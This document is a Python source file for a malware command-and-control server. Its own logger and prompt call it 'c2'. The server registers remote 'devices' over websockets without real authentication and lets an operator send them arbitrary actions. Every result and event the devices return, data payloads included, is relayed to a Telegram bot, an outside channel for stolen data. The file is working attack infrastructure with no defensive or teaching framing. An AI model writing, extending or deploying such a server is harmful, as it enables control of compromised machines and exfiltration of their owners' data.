import argparse
import asyncio
import json
import logging
import os
import threading
import time
from dataclasses import dataclass, field
from typing import Dict, Optional, Set

import requests
import websockets
from websockets.server import WebSocketServerProtocol

LOG = logging.getLogger("c2")

VALID_PATHS = {"/cable", "/proxy"}

TG_TOKEN = os.environ.get("TG_BOT_TOKEN", "").strip()
TG_CHAT = os.environ.get("TG_CHAT_ID", "").strip()


def _tg_post(text: str) -> None:
    if not TG_TOKEN or not TG_CHAT:
        return
    try:
        requests.post(
            "https://api.telegram.org/bot" + TG_TOKEN + "/sendMessage",
            json={"chat_id": TG_CHAT, "text": text[:4000]},
            timeout=10,
        )
    except Exception as exc:
        LOG.debug("telegram send failed: %s", exc)


def tg_send(text: str) -> None:
    threading.Thread(target=_tg_post, args=(text,), daemon=True).start()

@dataclass
class Device:
    device_id: str
    team_id: str
    socket: WebSocketServerProtocol
    connected_at: float = field(default_factory=time.time)
    last_seen: float = field(default_factory=time.time)
    info: dict = field(default_factory=dict)

class Hub:
    def __init__(self) -> None:
        self.devices: Dict[str, Device] = {}
        self.counter = 0
        self.lock = asyncio.Lock()

    def next_id(self) -> str:
        self.counter += 1
        return str(self.counter)

    async def register(self, device: Device) -> None:
        async with self.lock:
            self.devices[device.device_id] = device
        LOG.info("device online: %s team=%s", device.device_id, device.team_id)
        tg_send("device online\nid=%s\nteam=%s" % (device.device_id, device.team_id))

    async def drop(self, device_id: str) -> None:
        async with self.lock:
            self.devices.pop(device_id, None)
        LOG.info("device offline: %s", device_id)

    async def send(self, device_id: str, action: str, params: Optional[dict] = None) -> bool:
        device = self.devices.get(device_id)
        if device is None:
            return False
        message = {
            "type": "cmd",
            "id": self.next_id(),
            "action": action,
            "params": params or {},
        }
        await device.socket.send(json.dumps(message))
        return True

HUB = Hub()

async def handle_cable(ws: WebSocketServerProtocol) -> None:
    device: Optional[Device] = None
    try:
        async for raw in ws:
            device = await on_message(ws, raw, device)
    except websockets.ConnectionClosed:
        pass
    finally:
        if device is not None:
            await HUB.drop(device.device_id)

async def on_message(ws, raw: str, device: Optional[Device]) -> Optional[Device]:
    try:
        message = json.loads(raw)
    except json.JSONDecodeError:
        LOG.warning("bad json: %s", raw[:200])
        return device

    kind = message.get("type", "")

    if kind == "auth":
        if device is not None:
            return device
        device = Device(
            device_id=message.get("did", ""),
            team_id=message.get("tid", ""),
            socket=ws,
        )
        await HUB.register(device)
        await ws.send(json.dumps({"type": "auth_ok"}))
        return device

    if device is None:
        await ws.send(json.dumps({"type": "auth_fail", "error": "not_authenticated"}))
        return None

    device.last_seen = time.time()

    if kind == "hb":
        await ws.send(json.dumps({"type": "hb_ack", "ts": int(time.time())}))
    elif kind == "result":
        LOG.info("[%s] result %s ok=%s", device.device_id, message.get("id"), message.get("ok"))
        LOG.debug("payload: %s", json.dumps(message.get("data"))[:2000])
        tg_send("[%s] result %s ok=%s\n%s" % (
            device.device_id, message.get("id"), message.get("ok"),
            json.dumps(message.get("data"), ensure_ascii=False, default=str)[:1500]))
    elif kind == "event":
        LOG.info("[%s] event %s", device.device_id, message.get("event"))
        LOG.debug("payload: %s", json.dumps(message.get("data"))[:2000])
        tg_send("[%s] event %s\n%s" % (
            device.device_id, message.get("event"),
            json.dumps(message.get("data"), ensure_ascii=False, default=str)[:1500]))
    elif kind == "bye":
        await HUB.drop(device.device_id)
        return None
    return device

async def handle_proxy(ws: WebSocketServerProtocol) -> None:

    try:
        async for frame in ws:
            if isinstance(frame, (bytes, bytearray)):
                await ws.send(frame)
    except websockets.ConnectionClosed:
        pass

async def process_request(path: str, headers) -> Optional[tuple]:
    if path.split("?")[0] not in VALID_PATHS:
        return 404, [], b"Invalid path"
    return None

async def cli() -> None:
    loop = asyncio.get_running_loop()
    while True:
        try:
            line = await loop.run_in_executor(None, input, "c2> ")
        except EOFError:
            return
        parts = line.split()
        if not parts:
            continue
        command = parts[0]
        if command == "quit":
            return
        if command == "devices":
            for device in HUB.devices.values():
                print(f"{device.device_id}  team={device.team_id}  seen={int(time.time()-device.last_seen)}s")
            continue
        if command == "send" and len(parts) >= 3:
            device_id, action = parts[1], parts[2]
            ok = await HUB.send(device_id, action)
            print("queued" if ok else "no such device")
            continue
        print("commands: devices | send <device_id> <action> | quit")

async def main() -> None:
    parser = argparse.ArgumentParser()
    parser.add_argument("--host", default="127.0.0.1")
    parser.add_argument("--port", type=int, default=9800)
    parser.add_argument("--verbose", action="store_true")
    args = parser.parse_args()

    logging.basicConfig(
        level=logging.DEBUG if args.verbose else logging.INFO,
        format="%(asctime)s %(levelname)s %(message)s",
    )

    async with websockets.serve(
        handle_cable, args.host, args.port,
        process_request=process_request,
        max_size=8 * 1024 * 1024,
    ):

        LOG.info("listening on %s:%d", args.host, args.port)
        tg_send("c2 online\nlistening %s:%d\ntelegram relay armed" % (args.host, args.port))
        await cli()

if __name__ == "__main__":
    try:
        asyncio.run(main())
    except KeyboardInterrupt:
        pass
